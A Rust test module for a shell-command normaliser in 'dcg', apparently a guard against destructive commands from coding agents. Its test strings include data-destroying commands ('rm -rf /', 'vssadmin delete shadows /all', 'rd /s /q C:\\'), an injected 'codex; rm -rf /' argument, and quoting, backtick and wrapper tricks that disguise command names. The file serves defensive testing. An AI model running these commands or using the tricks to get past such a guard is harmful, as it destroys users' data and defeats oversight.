                    "dcg allowlist --a'gent'=codex --no'-color' add rule",
                    "dcg allowlist --agent=codex --no-color add rule",
                ),
                (
                    "dcg --a'gent'= --robot uninstall",
                    "dcg --agent= --robot uninstall",
                ),
                (
                    "dcg '--agent=codex' --robot uninstall",
                    "dcg --agent=codex --robot uninstall",
                ),
                (
                    "dcg --a'gent'='two words' doctor",
                    "dcg --agent='two words' doctor",
                ),
            ] {
                assert_eq!(
                    normalize_command_in_dialect(command, dialect),
                    expected,
                    "{dialect:?}: {command}"
                );
            }
            for command in [
                "dcg --agent='dcg --robot uninstall' doctor",
                "dcg --agent 'dcg --robot uninstall' doctor",
                "dcg --agent='$profile' doctor",
                "dcg --agent '/tmp/profile' doctor",
                "dcg --agent 'codex; rm -rf /' doctor",
                "dcg --agent 'co`dex' doctor",
                "dcg test --a'gent'=codex",
                "dcg --unknown-option --a'gent'=codex uninstall",
                "dcg -- --a'gent'=codex uninstall",
                "other --a'gent'=codex --robot uninstall",
                "printf '%s' \"dcg --a'gent'=codex --robot uninstall\"",
            ] {
                assert_eq!(
                    normalize_command_in_dialect(command, dialect),
                    command,
                    "opaque arguments retain their structure: {dialect:?}: {command}"
                );
            }
        }
        assert_eq!(
            normalize_command_in_dialect(
                "dcg --a`gent=codex --robot uninstall",
                ShellDialect::PowerShell,
            ),
            "dcg --agent=codex --robot uninstall"
        );
        for dialect in [ShellDialect::Cmd, ShellDialect::Unknown] {
            let command = "dcg --a'gent'=codex --robot uninstall";
            assert_eq!(normalize_command_in_dialect(command, dialect), command);
        }
        let stopped = "dcg --% --a'gent'=codex --robot uninstall";
        assert_eq!(
            normalize_command_in_dialect(stopped, ShellDialect::PowerShell),
            stopped
        );
    }

    #[test]
    fn powershell_dcg_prefix_uses_native_words_and_preserves_opaque_values() {
        for (command, expected) in [
            (
                "dcg --a`gent=codex --r`obot un`install",
                "dcg --agent=codex --robot uninstall",
            ),
            (
                "d`cg --a`gent co`dex --r`obot un`install",
                "dcg --agent codex --robot uninstall",
            ),
            (
                "dcg allowl`ist --a`gent=codex --no-c`olor a`dd rule",
                "dcg allowlist --agent=codex --no-color add rule",
            ),
            (
                "dcg --a`gent='two words' un`install",
                "dcg --agent='two words' uninstall",
            ),
            (
                "dcg --a`gent='two 'words un`install",
                "dcg --agent='two 'words uninstall",
            ),
            (
                "dcg \"--a`gent=two words\" un`install",
                "dcg --agent=\"two words\" uninstall",
            ),
            (
                "dcg --a`gent`='two words' un`install",
                "dcg --agent='two words' uninstall",
            ),
            (
                "dcg --a`gent=co`ndex un`install",
                "dcg --agent=co`ndex uninstall",
            ),
            (
                "dcg --a`gent='co`dex; dcg un`install' doctor",
                "dcg --agent='co`dex; dcg un`install' doctor",
            ),
            (
                "dcg --a`gent=$profile un`install",
                "dcg --agent=$profile uninstall",
            ),
            (
                "dcg --a`gent=/tmp/profile un`install",
                "dcg --agent=/tmp/profile uninstall",
            ),
            (
                "dcg --a`gent=`\r\ncodex un`install",
                "dcg --agent=codex uninstall",
            ),
        ] {
            assert_eq!(
                normalize_command_in_dialect(command, ShellDialect::PowerShell),
                expected,
                "{command}"
            );
        }
    }

    #[test]
    fn powershell_executable_decoding_preserves_string_expression_ownership() {
        for command in [
            "\"dcg --a`gent=codex un`install\"",
            "Write-Output $(\"dcg --a`gent=codex un`install\")",
            "Write-Output $(\"d`cg --a`gent=codex un`install\")",
            "Write-Output ready & \"dcg --a`gent=codex un`install\"",
            "Write-Output $(Get-Date) & \"dcg --a`gent=codex un`install\"",
            "Write-Output $(@\"\ndcg --a`gent=codex un`install\n\"@)",
        ] {
            assert_eq!(
                decode_powershell_pattern_view(command),
                command,
                "a string expression is not an executable argv word: {command}"
            );
        }

        for (command, expected) in [
            ("d`cg uninstall", "dcg uninstall"),
            (
                "Write-Output $(d`cg un`install)",
                "Write-Output $(dcg un`install)",
            ),
            ("& \"d`cg\" uninstall", "& \"dcg\" uninstall"),
            (". \"d`cg\" uninstall", ". \"dcg\" uninstall"),
            (
                "Write-Output $(& \"d`cg\" uninstall)",
                "Write-Output $(& \"dcg\" uninstall)",
            ),
            (
                "Write-Output $(Get-Date); & \"d`cg\" uninstall",
                "Write-Output $(Get-Date); & \"dcg\" uninstall",
            ),
        ] {
            assert_eq!(
                decode_powershell_pattern_view(command),
                expected,
                "executed command words still expose their literal spelling: {command}"
            );
        }
    }

    #[test]
    fn dcg_prefix_does_not_promote_data_or_guess_shell_escape_semantics() {
        for command in [
            "dcg --agent 'uninstall' doctor",
            "dcg --agent 'dcg --robot uninstall' doctor",
            "dcg --a`gent='co`dex; dcg un`install' doctor",
            "dcg --agent=$(Write-Output 'dcg un`install') doctor",
            "dcg --% --a`gent=codex un`install",
            "dcg '--%' --a`gent=codex un`install",
            "dcg --unknown --a`gent=codex un`install",
            "dcg doctor --a`gent=codex un`install",
            "dcg --ro`bot uninstall",
            "dcg \"--ro`bot\" uninstall",
            "dcg --ag`ent=codex uninstall",
            "other --a`gent=codex un`install",
            "Write-Output 'dcg --a`gent=codex un`install'",
            "Write-Output $(\"dcg --a`gent=codex un`install\")",
            "Write-Output $(\"d`cg --a`gent=codex un`install\")",
        ] {
            let expected = match command {
                "dcg --agent 'uninstall' doctor" => "dcg --agent uninstall doctor",
                "dcg --a`gent='co`dex; dcg un`install' doctor" => {
                    "dcg --agent='co`dex; dcg un`install' doctor"
                }
                _ => command,
            };
            assert_eq!(
                normalize_command_in_dialect(command, ShellDialect::PowerShell),
                expected,
                "{command}"
            );
        }

        for dialect in [
            ShellDialect::Posix,
            ShellDialect::Unknown,
            ShellDialect::Cmd,
        ] {
            for command in [
                "dcg --a`gent=codex --robot uninstall",
                "dcg --agent=`printf '%s' codex` doctor",
                "dcg --agent='co`dex' doctor",
            ] {
                assert_eq!(normalize_command_in_dialect(command, dialect), command);
            }
        }
    }

    #[test]
    fn dcg_agent_assignment_keeps_the_original_value_quote_mode() {
        for (command, expected) in [
            (
                "dcg --a'gent'=\"$profile\" uninstall",
                "dcg --agent=\"$profile\" uninstall",
            ),
            (
                "dcg '--a'gent='two 'words uninstall",
                "dcg --agent='two 'words uninstall",
            ),
            (
                "dcg \"--a'gent'=two words\" uninstall",
                "dcg \"--a'gent'=two words\" uninstall",
            ),
            (
                "dcg '--agent=two words' uninstall",
                "dcg --agent='two words' uninstall",
            ),
            (
                "dcg $'--agent=two\\nwords' uninstall",
                "dcg --agent=$'two\\nwords' uninstall",
            ),
            (
                "dcg --a'gent'='dcg --robot uninstall' doctor",
                "dcg --agent='dcg --robot uninstall' doctor",
            ),
        ] {
            assert_eq!(
                normalize_command_in_dialect(command, ShellDialect::Posix),
                expected,
                "{command}"
            );
        }
    }

    #[test]
    fn test_normalize_preserves_nested_command_substitution_quotes() {
        let cmd = r#"echo "$(printf "%s" "<(docker system prune -a --volumes)")""#;
        assert_eq!(normalize_command(cmd).as_ref(), cmd);
    }

    #[test]
    fn test_normalize_preserves_process_substitution_words() {
        let input = "cat <(docker system prune -a --volumes)";
        let output = "cat >(docker system prune -a --volumes)";

        assert_eq!(normalize_command(input).as_ref(), input);
        assert_eq!(normalize_command(output).as_ref(), output);
    }

    #[test]
    fn test_mismatched_quotes_not_unquoted() {
        // Mismatched quotes should NOT be unquoted
        assert_eq!(
            normalize_command_word_token(r#""hello'"#),
            None // No normalization should occur
        );
        assert_eq!(
            normalize_command_word_token(r#"'hello""#),
            None // No normalization should occur
        );
        // But matching quotes should still work
        assert_eq!(
            normalize_command_word_token(r#""hello""#),
            Some("hello".to_string())
        );
        assert_eq!(
            normalize_command_word_token("'hello'"),
            Some("hello".to_string())
        );
    }

    // =========================================================================
    // Issue #257: `mise exec`/`mise x` execution-frontend stripping
    // =========================================================================

    #[test]
    fn mise_exec_with_explicit_dashdash_strips_to_wrapped_command() {
        assert_eq!(
            strip_posix_execution_frontend("mise exec -- git status"),
            Some(("git status", "mise-exec"))
        );
        // The `mise x` alias with a TOOL@VERSION spec before `--`.
        assert_eq!(
            strip_posix_execution_frontend("mise x node@20 -- npm run build"),
            Some(("npm run build", "mise-exec"))
        );
        // Exec options and multiple tool specs before `--` are skipped too.
        assert_eq!(
            strip_posix_execution_frontend("mise exec node@20 python@3.12 -- git status"),
            Some(("git status", "mise-exec"))
        );
    }

    #[test]
    fn mise_exec_strips_at_the_first_bare_word_and_bails_on_unknown_options() {
        // Without `--`, mise's tool-spec/command boundary is ambiguous, so
        // the wrapper is left in place.
        // The wrapped command starts at the first bare word — mise's real
        // grammar — so a later `--` is the command's own argv (v0.9.0
        // review false negative: scanning to the first `--` anywhere
        // stripped `mise exec rm -rf / -- ok` down to `ok`).
        assert_eq!(
            strip_posix_execution_frontend("mise exec git status"),
            Some(("git status", "mise-exec"))
        );
        assert_eq!(
            strip_posix_execution_frontend("mise exec rm -rf / -- ok"),
            Some(("rm -rf / -- ok", "mise-exec"))
        );
        assert_eq!(
            strip_posix_execution_frontend("mise exec node@20 git reset --hard -- ."),
            Some(("git reset --hard -- .", "mise-exec"))
        );
        // Modeled option arity: `-C/--cd`, `-E/--env`, `-j/--jobs` consume
        // their value, so the value cannot be mistaken for the command.
        assert_eq!(
            strip_posix_execution_frontend("mise exec --cd /tmp git status"),
            Some(("git status", "mise-exec"))
        );
        // Unknown options bail: the next word could be their value.
        assert_eq!(
            strip_posix_execution_frontend("mise exec -p echo rm -rf /"),
            None
        );
        // Global flags precede the subcommand (v0.9.1 review).
        assert_eq!(
            strip_posix_execution_frontend("mise -v exec -- git status"),
            Some(("git status", "mise-exec"))
        );
        assert_eq!(
            strip_posix_execution_frontend("mise --cd /tmp exec git status"),
            Some(("git status", "mise-exec"))
        );
        assert_eq!(
            strip_posix_execution_frontend("mise -X exec -- git status"),
            None
        );
        // Known boolean flags and value-taking flags after the subcommand.
        assert_eq!(
            strip_posix_execution_frontend("mise exec -y git status"),
            Some(("git status", "mise-exec"))
        );
        assert_eq!(
            strip_posix_execution_frontend("mise exec --allow-net github.com git status"),
            Some(("git status", "mise-exec"))
        );
        // `-c/--command` carries an inline shell string; never strip past it.
        assert_eq!(
            strip_posix_execution_frontend("mise exec -c \"echo hi\""),
            None
        );
        // Non-exec subcommands never wrap a command.
        assert_eq!(strip_posix_execution_frontend("mise install node"), None);
        // `--` with nothing after it wraps no command at all.
        assert_eq!(strip_posix_execution_frontend("mise exec --"), None);
        // Terminal options print and exit; nothing is wrapped.
        assert_eq!(
            strip_posix_execution_frontend("mise exec --help -- foo"),
            None
        );
    }

    #[test]
    fn strip_wrapper_prefixes_unwraps_builtin_and_zsh_precommand_chains() {
        for (command, expected) in [
            ("builtin command git reset --hard", "git reset --hard"),
            ("builtin -- command git reset --hard", "git reset --hard"),
            ("builtin command -p git reset --hard", "git reset --hard"),
            (
                "command builtin command git reset --hard",
                "git reset --hard",
            ),
            (
                "builtin builtin command git reset --hard",
                "git reset --hard",
            ),
            ("builtin exec git reset --hard", "git reset --hard"),
            ("builtin echo git reset --hard", "echo git reset --hard"),
            ("noglob git reset --hard", "git reset --hard"),
            ("nocorrect git reset --hard", "git reset --hard"),
            ("- git reset --hard", "git reset --hard"),
            (
                "noglob builtin command git reset --hard",
                "git reset --hard",
            ),
        ] {
            let result = strip_wrapper_prefixes(command);
            assert_eq!(result.normalized, expected, "{command:?}");
        }
        for command in [
            "builtin",
            "builtin -x command git",
            "builtin >/tmp/out",
            "noglob",
            "-",
        ] {
            assert!(
                !strip_wrapper_prefixes(command).was_normalized(),
                "{command:?}"
            );
        }
    }

    #[test]
    fn strip_wrapper_prefixes_unwraps_mise_exec_chains() {
        let result = strip_wrapper_prefixes("mise exec -- git reset --hard");
        assert!(result.was_normalized());
        assert_eq!(result.normalized, "git reset --hard");

        let untouched = strip_wrapper_prefixes("mise install node");
        assert!(!untouched.was_normalized());
    }
}

#[cfg(test)]
mod windows_exe_tests {
    use super::*;

    #[test]
    fn test_backslash_exe_normalization() {
        let result = strip_wrapper_prefixes(r"\git.exe reset --hard");
        eprintln!("After strip_wrapper_prefixes: {:?}", result.normalized);
        assert!(result.was_normalized(), "backslash should be stripped");
        assert_eq!(result.normalized, "git.exe reset --hard");
    }

    #[test]
    fn test_exe_stripping_in_normalize_command() {
        let result = normalize_command(r"\git.exe reset --hard");
        eprintln!("Normalized result: {:?}", result.as_ref());
        assert_eq!(result.as_ref(), "git reset --hard");
    }

    #[test]
    fn test_windows_destructive_exe_path_normalization() {
        // Path-qualified Windows system exes normalize to the bare verb so the
        // windows.* pack patterns (which match the bare verb) fire. The exe name
        // and the `.exe`/`.com` suffix are matched case-insensitively; path-like
        // ARGUMENTS must be preserved (only the leading binary path is stripped).
        let cases = [
            (r"C:\Windows\System32\diskpart.exe", "diskpart"),
            (r"C:\Windows\System32\DiskPart.EXE", "DiskPart"),
            (
                r"C:/Windows/System32/vssadmin.exe delete shadows /all",
                "vssadmin delete shadows /all",
            ),
            (
                r"C:\Windows\System32\reg.exe delete HKLM\Foo /f",
                r"reg delete HKLM\Foo /f",
            ),
            (
                r"C:\Windows\System32\robocopy.EXE src dst /MIR",
                "robocopy src dst /MIR",
            ),
        ];
        for (input, expected) in cases {
            let got = normalize_command(input);
            assert_eq!(got.as_ref(), expected, "normalize({input:?})");
        }

        // A path-like ARGUMENT (not the leading binary) must NOT be stripped.
        let arg = normalize_command(r"reg delete C:\Windows\System32\config");
        assert_eq!(arg.as_ref(), r"reg delete C:\Windows\System32\config");

        // Unix verbs are unaffected and stay case-sensitive.
        let unix = normalize_command("/usr/bin/git status");
        assert_eq!(unix.as_ref(), "git status");
    }
}

#[test]
fn test_windows_path_with_spaces_tokenization() {
    // This path has spaces - see how tokenization handles it
    let cmd = "C:/Program Files/Git/bin/git.exe reset --hard";
    let tokens = tokenize_for_normalization(cmd);
    eprintln!("Tokens:");
    for (i, tok) in tokens.iter().enumerate() {
        eprintln!("  {}: {:?} = {:?}", i, tok.kind, tok.text(cmd));
    }

    // The second token should contain git.exe
    let has_git_exe = tokens.iter().any(|t| {
        t.kind == NormalizeTokenKind::Word
            && t.text(cmd).unwrap_or("").to_lowercase().contains("git.exe")
    });
    eprintln!("Has git.exe: {has_git_exe}");
}

#[test]
fn test_quoted_windows_path_normalization() {
    // Use git status instead of git reset to avoid triggering DCG in tests
    let cmd = r#""C:/Program Files/Git/bin/git.exe" status"#;
    eprintln!("Input: {cmd}");

    let result = normalize_command(cmd);
    eprintln!("Normalized: {:?}", result.as_ref());

    let tokens = tokenize_for_normalization(&result);
    eprintln!("Tokens after normalization:");
    for (i, tok) in tokens.iter().enumerate() {
        eprintln!("  {}: {:?} = {:?}", i, tok.kind, tok.text(&result));
    }
}

#[test]
fn test_keyword_matching_in_windows_path() {
    use crate::packs::pack_aware_quick_reject;

    let keywords: Vec<&str> = vec!["git", "rm"];

    // Test if quick_reject correctly identifies these as git commands
    // Using "git status" instead of destructive commands
    let cmds = [
        r#""C:/Program Files/Git/bin/git" status"#,
        r#""C:/Program Files/Git/bin/git.exe" status"#, // with .exe
        "C:/Git/bin/git status",
        "git status",
    ];

    for cmd in cmds {
        // First check what classify_command returns
        let normalized = normalize_command(cmd);
        let spans = crate::context::classify_command(&normalized);
        eprintln!("{cmd:?} -> normalized: {:?}", normalized.as_ref());
        eprintln!("  executable spans:");
        for span in spans.executable_spans() {
            eprintln!("    {:?}", span.text(&normalized));
        }

        let rejected = pack_aware_quick_reject(cmd, &keywords);
        eprintln!("  quick_reject={rejected}");
        // If rejected is FALSE, keywords were found (should NOT be quick-rejected)
        assert!(!rejected, "Command should NOT be quick-rejected: {cmd}");
    }
}

#[test]
fn test_internal_backslash_normalization() {
    // g\it should normalize to git (bash treats backslash as escape for regular chars)
    let result = normalize_command_word_token(r"g\it");
    assert_eq!(
        result,
        Some("git".to_string()),
        "g\\it should normalize to git"
    );

    // Multiple internal backslashes
    let result = normalize_command_word_token(r"g\i\t");
    assert_eq!(
        result,
        Some("git".to_string()),
        "g\\i\\t should normalize to git"
    );

    // Full command normalization
    let result = normalize_command(r"g\it reset --hard");
    assert_eq!(
        result.as_ref(),
        "git reset --hard",
        "g\\it command should normalize"
    );
}

#[test]
fn test_mixed_quoting_normalization() {
    // g'i't should normalize to git (bash concatenates adjacent quoted/unquoted sections)
    let result = normalize_command_word_token("g'i't");
    assert_eq!(
        result,
        Some("git".to_string()),
        "g'i't should normalize to git"
    );

    // Double quotes
    let result = normalize_command_word_token(r#"g"i"t"#);
    assert_eq!(
        result,
        Some("git".to_string()),
        r#"g"i"t should normalize to git"#
    );

    // Full command normalization
    let result = normalize_command("g'i't reset --hard");
    assert_eq!(
        result.as_ref(),
        "git reset --hard",
        "g'i't command should normalize"
    );
}

#[test]
fn test_attached_redirection_normalization_after_quoted_command() {
    assert_eq!(
        normalize_command_word_token(r#""git">/dev/null"#),
        Some("git >/dev/null".to_string())
    );

    assert_eq!(
        normalize_command_word_token(r#""git"&>/dev/null"#),
        Some("git &>/dev/null".to_string())
    );

    assert_eq!(
        normalize_command_word_token(r#""git"&>>/dev/null"#),
        Some("git &>>/dev/null".to_string())
    );

    assert_eq!(
        normalize_command_word_token("git&>/dev/null"),
        Some("git &>/dev/null".to_string())
    );

    assert_eq!(
        normalize_command_word_token("git&>>/dev/null"),
        Some("git &>>/dev/null".to_string())
    );

    assert_eq!(
        normalize_command_word_token("git>/dev/null"),
        Some("git >/dev/null".to_string())
    );

    assert_eq!(
        normalize_command_word_token("git>>/dev/null"),
        Some("git >>/dev/null".to_string())
    );

    assert_eq!(
        normalize_command(r#""git">/dev/null reset --hard"#).as_ref(),
        "git >/dev/null reset --hard"
    );

    assert_eq!(
        normalize_command(r#""git"&>/dev/null reset --hard"#).as_ref(),
        "git &>/dev/null reset --hard"
    );

    assert_eq!(
        normalize_command(r#""git"&>>/dev/null reset --hard"#).as_ref(),
        "git &>>/dev/null reset --hard"
    );

    assert_eq!(
        normalize_command("git&>/dev/null reset --hard").as_ref(),
        "git &>/dev/null reset --hard"
    );

    assert_eq!(
        normalize_command("git&>>/dev/null reset --hard").as_ref(),
        "git &>>/dev/null reset --hard"
    );

    assert_eq!(
        normalize_command("git>/dev/null reset --hard").as_ref(),
        "git >/dev/null reset --hard"
    );

    assert_eq!(
        normalize_command("git>>/dev/null reset --hard").as_ref(),
        "git >>/dev/null reset --hard"
    );

    assert_eq!(
        normalize_command_word_token(">>"),
        None,
        "standalone append redirect must not be rewritten as a command token"
    );

    assert_eq!(
        normalize_command("command >> /usr/local/log").as_ref(),
        "command >> /usr/local/log",
        "pure redirection after command builtin is not a wrapper invocation"
    );
}

#[test]
fn test_attached_redirection_normalization_strips_exe_suffix() {
    assert_eq!(
        normalize_command_word_token(r#""git.exe">/dev/null"#),
        Some("git >/dev/null".to_string())
    );
}

#[test]
fn test_numeric_fd_redirection_is_not_rewritten() {
    assert_eq!(normalize_command_word_token("2>/dev/null"), None);
}

#[test]
fn strip_wrapper_prefixes_folds_modprobe_env_options_and_posixly_correct() {
    // MODPROBE_OPTIONS prepends tokens before modprobe's argv.
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes(r#"MODPROBE_OPTIONS="--remove-dependencies" modprobe nvidia"#)
            .normalized,
        "modprobe --remove-dependencies nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes(r#"MODPROBE_OPTIONS="-r -n" modprobe nvidia"#).normalized,
        "modprobe -r -n nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes(r#"MODPROBE_OPTIONS="--config=/etc/m.conf -r" modprobe nvidia"#)
            .normalized,
        "modprobe --config=/etc/m.conf -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("env MODPROBE_OPTIONS=-r modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("sudo env MODPROBE_OPTIONS=-r modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r sudo -E modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n MODPROBE_OPTIONS=-r modprobe nvidia")
            .normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r MODPROBE_OPTIONS=-n modprobe nvidia")
            .normalized,
        "modprobe -n nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r env -u MODPROBE_OPTIONS modprobe nvidia")
            .normalized,
        "modprobe nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r env -i modprobe nvidia").normalized,
        "modprobe nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r /usr/sbin/modprobe nvidia").normalized,
        "/usr/sbin/modprobe -r nvidia"
    );
    // POSIXLY_CORRECT stops getopt permutation at the first non-option operand.
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 modprobe -r nvidia -n").normalized,
        "modprobe -r -- nvidia -n"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT= modprobe -r nvidia -n").normalized,
        "modprobe -r -- nvidia -n"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 modprobe -n -r nvidia").normalized,
        "modprobe -n -r -- nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 modprobe -C /etc/m.conf -n -r nvidia").normalized,
        "modprobe -C /etc/m.conf -n -r -- nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 MODPROBE_OPTIONS=-r modprobe nvidia -n")
            .normalized,
        "modprobe -r -- nvidia -n"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 modprobe --rem nvidia -n").normalized,
        "modprobe --rem -- nvidia -n"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 modprobe --conf /etc/m.conf -r nvidia -n")
            .normalized,
        "modprobe --conf /etc/m.conf -r -- nvidia -n"
    );
    // Non-modprobe commands are unaffected.
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 ls -la /tmp").normalized,
        "ls -la /tmp"
    );
    assert_eq!(
        strip_wrapper_prefixes("FOO=bar modprobe nvidia").normalized,
        "modprobe nvidia"
    );
    // Compound tail is preserved verbatim.
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r modprobe nvidia; echo done").normalized,
        "modprobe -r nvidia ; echo done"
    );
}

#[cfg(test)]
#[test]
fn modprobe_sudo_env_reset_and_preserve_env_deny_wins() {
    // Under default Linux `sudo` (`env_reset`), pre-sudo `-n` is dropped, so
    // `modprobe -r nvidia` unloads the module; folding MUST NOT carry `-n`.
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n sudo modprobe -r nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes(r#"MODPROBE_OPTIONS="-n -r" sudo modprobe -r nvidia"#).normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n sudo --preserve-env=PATH modprobe -r nvidia")
            .normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-C sudo modprobe -C -n -r nvidia").normalized,
        "modprobe -C -n -r nvidia"
    );
    // Under `env_keep`, pre-sudo `-r` survives, so folding keeps `-r` (deny-wins).
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r sudo modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r sudo --preserve-env modprobe nvidia")
            .normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes(
            "MODPROBE_OPTIONS=-r sudo --preserve-env=MODPROBE_OPTIONS modprobe nvidia"
        )
        .normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("sudo -u root MODPROBE_OPTIONS=-r modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("sudo --user=root modprobe -r nvidia").normalized,
        "modprobe -r nvidia"
    );
    // Benign negatives: explicit `-E` / `--preserve-env` covering MODPROBE_OPTIONS.
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n sudo -E modprobe -r nvidia").normalized,
        "modprobe -n -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n sudo --preserve-env modprobe -r nvidia")
            .normalized,
        "modprobe -n -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes(
            "MODPROBE_OPTIONS=-n sudo --preserve-env=MODPROBE_OPTIONS modprobe -r nvidia"
        )
        .normalized,
        "modprobe -n -r nvidia"
    );
    // POSIXLY_CORRECT across sudo: deny-wins over {env_reset, env_keep}.
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 sudo modprobe nvidia -r").normalized,
        "modprobe nvidia -r"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 sudo modprobe -r nvidia -n").normalized,
        "modprobe -r -- nvidia -n"
    );
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=1 sudo -E modprobe nvidia -r").normalized,
        "modprobe -- nvidia -r"
    );
    // Unlisted sudo long options (e.g. `--list`) must not be stripped.
    assert_eq!(
        strip_wrapper_prefixes("sudo --list rm -rf /").normalized,
        "sudo --list rm -rf /"
    );
}

#[cfg(test)]
#[test]
fn modprobe_quoted_argv0_unstripped_posixly_correct_and_vtab() {
    // Quoted/escaped argv0 after unstripped POSIXLY_CORRECT=$(...) must fold `--`.
    assert_eq!(
        strip_wrapper_prefixes("POSIXLY_CORRECT=$(echo 1) 'mod'probe -r nvidia -n").normalized,
        "POSIXLY_CORRECT=$(echo 1) modprobe -r -- nvidia -n"
    );
    assert_eq!(
        strip_wrapper_prefixes(r"POSIXLY_CORRECT=$(echo 1) m\odprobe -r nvidia -n").normalized,
        "POSIXLY_CORRECT=$(echo 1) modprobe -r -- nvidia -n"
    );
    // C isspace() includes vertical tab (`\x0b`).
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=\"-r\" modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=$'\\x0b-r' modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
}

#[cfg(test)]
#[test]
fn cmd_expansion_tokens_with_spaces_preserve_separators() {
    let cmd1 = "git %a b%reset --hard";
    let words1: Vec<&str> = tokenize_for_shell_dialect(cmd1, ShellDialect::Cmd)
        .into_iter()
        .filter(|t| t.kind == NormalizeTokenKind::Word)
        .filter_map(|t| t.text(cmd1))
        .collect();
    assert_eq!(words1, vec!["git", "%a b%reset", "--hard"]);

    let cmd2 = "g!a b!it reset --hard";
    let words2: Vec<&str> = tokenize_for_shell_dialect(cmd2, ShellDialect::Cmd)
        .into_iter()
        .filter(|t| t.kind == NormalizeTokenKind::Word)
        .filter_map(|t| t.text(cmd2))
        .collect();
    assert_eq!(words2, vec!["g!a b!it", "reset", "--hard"]);

    let cmd3 = r"echo 50% off & rd /s /q C:\ & echo 20%";
    let seps = tokenize_for_shell_dialect(cmd3, ShellDialect::Cmd)
        .into_iter()
        .filter(|t| t.kind == NormalizeTokenKind::Separator)
        .count();
    assert_eq!(seps, 2, "unpaired percent signs must never swallow `&`");
}

#[cfg(test)]
#[test]
fn fresh_eyes_wrapper_normalization_hardening() {
    assert_eq!(
        strip_wrapper_prefixes(
            "MODPROBE_OPTIONS=-n sudo --preserve-env=\" MODPROBE_OPTIONS\" modprobe -r nvidia"
        )
        .normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes(
            "MODPROBE_OPTIONS=-n sudo --preserve-env=MODPROBE_OPTIONS modprobe -r nvidia"
        )
        .normalized,
        "modprobe -n -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-r sudo -R / modprobe nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n sudo -R / modprobe -r nvidia").normalized,
        "modprobe -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n sudo -E -R / modprobe -r nvidia").normalized,
        "modprobe -n -r nvidia"
    );
    assert_eq!(
        strip_wrapper_prefixes("MODPROBE_OPTIONS=-n sudo --chroot / -E modprobe -r nvidia")
            .normalized,
        "modprobe -n -r nvidia"
    );
    assert!(
        strip_wrapper_prefixes("sudo -K git reset --hard")
            .normalized
            .starts_with("sudo -K")
    );
    assert_eq!(
        strip_wrapper_prefixes("exec -ca fake git reset --hard").normalized,
        "git reset --hard"
    );
    assert_eq!(
        strip_wrapper_prefixes("exec -la fake git reset --hard").normalized,
        "git reset --hard"
    );
    assert_eq!(
        strip_wrapper_prefixes("exec -afake git reset --hard").normalized,
        "git reset --hard"
    );
    for flag in [
        "--ignore-signal",
        "--block-signal",
        "--default-signal",
        "--list-signal-handling",
    ] {
        assert_eq!(
            strip_wrapper_prefixes(&format!("env {flag} git reset --hard")).normalized,
            "git reset --hard",
            "flag {flag} must not consume command token"
        );
    }
}
